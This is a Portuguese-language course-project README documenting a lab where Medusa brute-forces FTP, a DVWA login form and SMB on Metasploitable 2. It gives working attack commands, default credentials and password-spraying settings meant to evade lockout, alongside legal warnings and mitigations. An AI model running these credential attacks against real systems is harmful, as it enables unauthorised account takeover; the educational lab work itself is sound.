# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> **Desafio DIO — Formação Cybersecurity**
> Implementação, documentação e análise de ataques de força bruta em ambiente de laboratório **controlado, isolado e autorizado**, usando **Kali Linux** e a ferramenta **Medusa** contra alvos vulneráveis propositais (**Metasploitable 2** e **DVWA**).

---

## ⚠️ Aviso Legal e Ético

Este projeto tem **finalidade exclusivamente educacional**. Todos os testes foram executados em um **laboratório isolado**, montado em máquinas virtuais numa **rede interna (host-only)**, sem qualquer conexão com a internet ou com sistemas de terceiros.

- **Nunca** execute estas técnicas contra sistemas, redes ou contas que você não possua ou para os quais não tenha **autorização formal e por escrito**.
- Ataques de força bruta contra sistemas de terceiros são **crime** (no Brasil, enquadrável na Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e no Marco Civil da Internet).
- O objetivo aqui é **entender o ataque para saber defender**. Cada cenário é acompanhado de uma seção de **mitigação**.

---

## 📑 Índice

1. [Objetivo do Desafio](#-objetivo-do-desafio)
2. [O que é um Ataque de Força Bruta](#-o-que-é-um-ataque-de-força-bruta)
3. [Ferramentas Utilizadas](#-ferramentas-utilizadas)
4. [Preparação do Ambiente](#-preparação-do-ambiente)
5. [Enumeração com Nmap](#-enumeração-com-nmap)
6. [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp-metasploitable-2)
7. [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Validação dos Acessos Obtidos](#-validação-dos-acessos-obtidos)
10. [Recomendações de Mitigação](#-recomendações-de-mitigação)
11. [Estrutura do Repositório](#-estrutura-do-repositório)
12. [Referências](#-referências)

---

## 🎯 Objetivo do Desafio

- Compreender, na prática, como funcionam ataques de **força bruta** contra diferentes serviços (FTP, Web e SMB).
- Utilizar o **Kali Linux** e o **Medusa** como ferramentas de auditoria de segurança em ambiente controlado.
- Documentar o processo técnico de forma clara, reprodutível e estruturada.
- Reconhecer vulnerabilidades comuns e **propor medidas de mitigação** para cada serviço.
- Usar o **GitHub** como portfólio técnico.

---

## 🧠 O que é um Ataque de Força Bruta

Um ataque de **força bruta** (*brute force*) consiste em tentar, de forma automatizada, **múltiplas combinações de credenciais** (usuário/senha) até encontrar uma válida. As principais variações são:

| Técnica | Descrição |
|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Lenta, mas exaustiva. |
| **Ataque de dicionário** | Usa uma lista pré-definida de senhas prováveis (*wordlist*). Rápido e eficaz contra senhas fracas. |
| **Password spraying** | Testa **poucas senhas comuns** contra **muitos usuários**, evitando o bloqueio por excesso de tentativas em uma única conta. |
| **Credential stuffing** | Reutiliza credenciais vazadas de outros serviços. |

Neste projeto trabalhamos com **ataque de dicionário** (cenários 1 e 2) e **password spraying** (cenário 3).

---

## 🧰 Ferramentas Utilizadas

| Ferramenta | Função |
|---|---|
| **VirtualBox** | Virtualizador que hospeda as VMs do laboratório. |
| **Kali Linux** | Distribuição Linux voltada a testes de segurança (máquina atacante). |
| **Metasploitable 2** | VM Linux intencionalmente vulnerável (alvo de FTP e SMB). |
| **DVWA** | *Damn Vulnerable Web Application* — app web vulnerável (alvo do formulário web). |
| **Nmap** | Scanner de portas e serviços, usado na fase de enumeração. |
| **Medusa** | *Brute-forcer* paralelo e modular, protagonista do projeto. |
| **enum4linux / smbclient** | Enumeração de usuários e compartilhamentos SMB. |

### Por que Medusa?

O Medusa é um *brute-forcer* de login **paralelo, modular e rápido**. Suas principais características:

- **Paralelismo** — testa várias conexões/hosts simultaneamente.
- **Modular** — cada protocolo é um módulo independente (`ftp`, `http`, `smbnt`, `ssh`, etc.).
- **Flexível** — aceita usuário/senha únicos, listas, ou combinações.

Verifique os módulos disponíveis na sua instalação:

```bash
medusa -d
```

---

## 🖥️ Preparação do Ambiente

O laboratório é composto por **duas máquinas virtuais** no VirtualBox, conectadas por uma **rede interna/host-only** (sem acesso à internet).

```
┌──────────────────────────────────────────────────────┐
│                  VirtualBox (Host)                     │
│                                                        │
│   ┌─────────────────┐        ┌──────────────────────┐ │
│   │   Kali Linux    │        │   Metasploitable 2   │ │
│   │   (Atacante)    │◄──────►│   + DVWA (Alvo)      │ │
│   │ 192.168.56.101  │  rede  │   192.168.56.102     │ │
│   └─────────────────┘ host-only└────────────────────┘ │
└──────────────────────────────────────────────────────┘
```

> Os IPs acima são **exemplos**. Confirme os endereços reais das suas VMs com `ip a` (Kali) e `ifconfig` (Metasploitable).

### Passo a passo

**1. Instalar o VirtualBox**
Baixe em [virtualbox.org](https://www.virtualbox.org/) e instale.

**2. Importar/criar a VM do Kali Linux**
Baixe a imagem oficial em [kali.org/get-kali](https://www.kali.org/get-kali/) (há imagens prontas para VirtualBox). Credenciais padrão da imagem pré-construída: `kali` / `kali`.

**3. Importar a VM do Metasploitable 2**
Baixe em [SourceForge](https://sourceforge.net/projects/metasploitable/). É um appliance pronto. Credenciais padrão: `msfadmin` / `msfadmin`.
> O DVWA já vem **pré-instalado** no Metasploitable 2, acessível via navegador em `http://<IP_METASPLOITABLE>/dvwa/`.

**4. Configurar a rede isolada**
Para **cada VM**, em *Configurações → Rede*:
- Selecione o adaptador como **Rede Interna** (*Internal Network*) ou **Host-Only Adapter**.
- Use o **mesmo nome de rede** nas duas VMs (ex.: `labsec`).

> ⚠️ **Nunca** use adaptador em modo *Bridge* ou *NAT* com o Metasploitable 2 — ele é extremamente vulnerável e **não pode** ficar exposto à sua rede real ou à internet.

**5. Verificar conectividade**

Na VM Kali, descubra seu próprio IP:
```bash
ip a
```

Descubra o IP do Metasploitable (faça login nele e rode):
```bash
ifconfig
```

Do Kali, teste a conectividade com o alvo:
```bash
ping -c 4 192.168.56.102
```

Se os pacotes retornarem (0% packet loss), o ambiente está pronto.

---

## 🔍 Enumeração com Nmap

Antes de atacar, precisamos **descobrir quais serviços estão ativos** no alvo. É a fase de reconhecimento.

**Varredura completa de portas e serviços:**

```bash
nmap -sV -sC -p- 192.168.56.102 -oN nmap_metasploitable.txt
```

| Flag | Significado |
|---|---|
| `-sV` | Detecta a **versão** dos serviços em cada porta. |
| `-sC` | Executa os **scripts padrão** do Nmap (NSE) para coletar mais informações. |
| `-p-` | Varre **todas** as 65.535 portas TCP (sem isso, varre só as 1000 mais comuns). |
| `-oN arquivo.txt` | Salva a saída em **formato normal** (legível) no arquivo. |
| `192.168.56.102` | IP do alvo. |

**Saída resumida esperada no Metasploitable 2:**

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
23/tcp   open  telnet      Linux telnetd
80/tcp   open  http        Apache httpd 2.2.8  (DVWA aqui)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp open  mysql       MySQL 5.0.51a
...
```

As portas que nos interessam: **21 (FTP)**, **80 (HTTP/DVWA)** e **139/445 (SMB)**.

---

## 🎯 Cenário 1 — Força Bruta em FTP (Metasploitable 2)

O serviço **FTP** (porta 21) transmite credenciais em **texto puro** e, no Metasploitable, aceita múltiplas tentativas sem bloqueio — alvo ideal para demonstração.

### Comando

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f -v 4
```

### Explicação de cada flag

| Flag | Significado |
|---|---|
| `-h 192.168.56.102` | **Host** alvo (um único IP). Use `-H arquivo` para vários hosts. |
| `-U wordlists/usuarios.txt` | Arquivo com a **lista de usuários** a testar. (`-u usuario` para um único.) |
| `-P wordlists/senhas.txt` | Arquivo com a **lista de senhas**. (`-p senha` para uma única.) |
| `-M ftp` | **Módulo** de protocolo a usar (FTP). |
| `-t 4` | Número de **threads** (tentativas em paralelo). Valores altos podem derrubar o serviço. |
| `-f` | **Para** assim que encontrar a primeira credencial válida **por host**. (`-F` para para todo o scan.) |
| `-v 4` | Nível de **verbosidade** (0 a 6); 4 mostra cada tentativa. |

### Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

📷 *Insira aqui o print da credencial encontrada → `images/01-ftp-medusa.png`*

---

## 🎯 Cenário 2 — Força Bruta em Formulário Web (DVWA)

Atacar um **formulário web** é mais complexo que FTP: o login é um `POST` HTTP, a aplicação usa **cookies de sessão**, e o DVWA ainda exige um **token anti-CSRF** (`user_token`) em níveis de segurança mais altos. Usaremos o módulo **`web-form`** do Medusa.

### Passo 1 — Preparar o DVWA

1. Acesse `http://192.168.56.102/dvwa/` no navegador do Kali.
2. Faça login (`admin` / `password`).
3. Em **DVWA Security**, defina o nível como **Low** (para a demonstração inicial).

### Passo 2 — Capturar os cookies de sessão

Precisamos do cookie `PHPSESSID` e do `security=low`. Obtenha-os com o DevTools do navegador (F12 → Application → Cookies) ou via `curl`:

```bash
curl -s -c - "http://192.168.56.102/dvwa/login.php" | grep PHPSESSID
```

Você obterá algo como: `PHPSESSID=abcd1234ef567890; security=low`

> 💡 Em níveis **Medium/High**, o formulário inclui um campo oculto `user_token` (CSRF) que muda a cada carregamento. O módulo `web-form` puro do Medusa **não** renova esse token automaticamente — por isso a demonstração com Medusa usa o nível **Low**. Para níveis com CSRF, a ferramenta recomendada é o **Hydra** com o módulo `http-post-form` combinado a scripts, ou o **Burp Suite Intruder**. Documentamos isso aqui como aprendizado.

### Passo 3 — Analisar o formulário de login

O formulário do DVWA (nível Low) envia via `GET`/`POST` os campos:
- `username`
- `password`
- `Login=Login`

E retorna a mensagem **"Username and/or password incorrect."** em caso de falha. Essa string é nossa **condição de falha**.

### Comando (módulo web-form)

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/index.php" -m FORM-DATA:"GET?username=&USER&&password=&PASS&&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m HEADER:"Cookie: PHPSESSID=abcd1234ef567890; security=low" -t 2 -f -v 4
```

### Explicação dos parâmetros do módulo `web-form`

| Parâmetro | Significado |
|---|---|
| `-M web-form` | Módulo de ataque a **formulários HTTP**. |
| `-m FORM:"..."` | **Caminho (path)** da página que recebe o login. |
| `-m FORM-DATA:"..."` | Método e corpo da requisição. `&USER&` e `&PASS&` são **marcadores** substituídos pelas tentativas. |
| `-m DENY-SIGNAL:"..."` | **String que indica falha** de login. Se ela *não* aparecer, o Medusa considera sucesso. |
| `-m HEADER:"Cookie: ..."` | Injeta o **cookie de sessão** capturado no passo 2. |
| `-t 2` | Threads (menor em web para não sobrecarregar o servidor). |

### Resultado esperado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

📷 *Insira aqui o print do ataque ao DVWA → `images/02-dvwa-webform.png`*

---

## 🎯 Cenário 3 — Password Spraying em SMB

Em vez de bombardear **uma** conta com muitas senhas (o que dispara bloqueios), o **password spraying** testa **poucas senhas comuns** contra **muitos usuários**. Primeiro precisamos **enumerar os usuários** do SMB.

### Passo 1 — Enumerar usuários SMB

```bash
enum4linux -U 192.168.56.102
```

| Flag | Significado |
|---|---|
| `-U` | Lista os **usuários** (via RID cycling / RPC). |

Alternativamente, com `smbclient`, liste os compartilhamentos:

```bash
smbclient -L //192.168.56.102 -N
```

| Flag | Significado |
|---|---|
| `-L` | Lista os **shares** (compartilhamentos) disponíveis. |
| `-N` | Não solicita senha (sessão **nula/anônima**). |

Dos resultados, montamos `wordlists/usuarios.txt` com nomes reais encontrados (ex.: `msfadmin`, `user`, `service`, `postgres`).

### Passo 2 — Password spraying com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p "password" -M smbnt -t 1 -v 4
```

> Para pulverizar **mais de uma** senha comum, aponte `-P wordlists/senhas-comuns.txt` com um dicionário **curto** (3 a 5 senhas), mantendo `-t 1` para espaçar as tentativas por conta.

| Flag | Significado |
|---|---|
| `-p "password"` | Uma **única senha** testada contra todos os usuários (essência do spraying). |
| `-M smbnt` | Módulo **SMB** (compatível com Samba/Windows). |
| `-t 1` | **1 thread** — tentativas lentas e espaçadas para imitar o spraying e evitar bloqueios. |

### Resultado esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: password [SUCCESS]
```

📷 *Insira aqui o print da enumeração + spraying → `images/03-smb-spraying.png`*

---

## ✅ Validação dos Acessos Obtidos

Encontrar a credencial não basta — é preciso **comprovar o acesso**.

**FTP:**
```bash
ftp 192.168.56.102
# Name: msfadmin  |  Password: msfadmin
ftp> ls
ftp> pwd
```

**DVWA (web):** faça login no navegador com a credencial encontrada e capture a tela autenticada.

**SMB:**
```bash
smbclient //192.168.56.102/tmp -U msfadmin
# digite a senha encontrada e liste o conteúdo
smb: \> ls
```

📷 *Insira os prints de validação → `images/04-validacao-acessos.png`*

---

## 🛡️ Recomendações de Mitigação

O verdadeiro valor de um teste de força bruta é **aprender a bloqueá-lo**. Abaixo, defesas por serviço e gerais.

### 🔑 Política de senhas (geral)
- Exigir senhas **longas** (mín. 12–14 caracteres), com complexidade.
- Proibir senhas comuns e vazadas (comparar com listas como *HaveIBeenPwned*).
- Forçar troca de senhas padrão (`msfadmin`, `admin`, `root`) no primeiro uso.

### ⏱️ Rate limiting e bloqueio
- **fail2ban**: monitora logs e bloqueia IPs após N tentativas falhas.
  ```bash
  sudo apt install fail2ban
  # habilitar jails para sshd, vsftpd, etc. em /etc/fail2ban/jail.local
  ```
- **Bloqueio de contas** (*account lockout*): travar a conta após X tentativas (ex.: 5), com liberação temporizada — defesa direta contra força bruta, mas atenção ao *password spraying*, que a contorna atacando muitas contas.
- **Rate limiting** no nível de aplicação/WAF e **CAPTCHA** após falhas repetidas.

### 🔐 Autenticação forte
- **MFA / 2FA** em todos os serviços expostos — mesmo com a senha correta, o atacante não entra.
- Autenticação por **chave** (SSH keys) em vez de senha quando possível.

### 🗂️ Por serviço

| Serviço | Mitigações específicas |
|---|---|
| **FTP** | Desabilitar FTP legado; migrar para **SFTP/FTPS** (cifrado); desativar login anônimo; restringir por IP. |
| **Web (DVWA)** | Tokens **anti-CSRF** por requisição; bloqueio após tentativas; CAPTCHA; cabeçalhos de segurança; WAF. |
| **SMB** | Desabilitar **SMBv1**; desativar sessões nulas/anônimas; política de *lockout* no domínio; segmentação de rede; não expor 139/445 à internet. |

### 🧹 Higiene geral
- **Desabilitar serviços legados e desnecessários** (Telnet, SMBv1, FTP simples).
- **Monitoramento e alertas** (SIEM) para picos de tentativas de login.
- Manter sistemas **atualizados** (o Metasploitable é um museu de CVEs justamente por não ser atualizado).

---

## 📁 Estrutura do Repositório

```
.
├── README.md                  # Esta documentação
├── wordlists/
│   ├── usuarios.txt           # Lista de usuários de exemplo
│   ├── senhas.txt             # Lista de senhas de exemplo (dicionário)
│   └── senhas-comuns.txt      # Senhas comuns para password spraying
├── scripts/
│   ├── enumeracao.sh          # Enumeração com Nmap + descoberta de serviços
│   └── ataque-medusa.sh       # Execução dos 3 cenários com Medusa
└── images/
    └── README.md              # Guia de onde inserir as capturas de tela
```

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Kali Linux — Documentação](https://www.kali.org/docs/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa — Documentação (foofus)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Medusa — Página no Kali Tools](https://www.kali.org/tools/medusa/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — Guia de Exploração (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [fail2ban — Projeto Oficial](https://github.com/fail2ban/fail2ban)

---

> 📝 Projeto desenvolvido como parte da **Formação em Cybersecurity da [DIO](https://www.dio.me/)**.
> Ambiente 100% isolado e autorizado. Uso exclusivamente educacional.
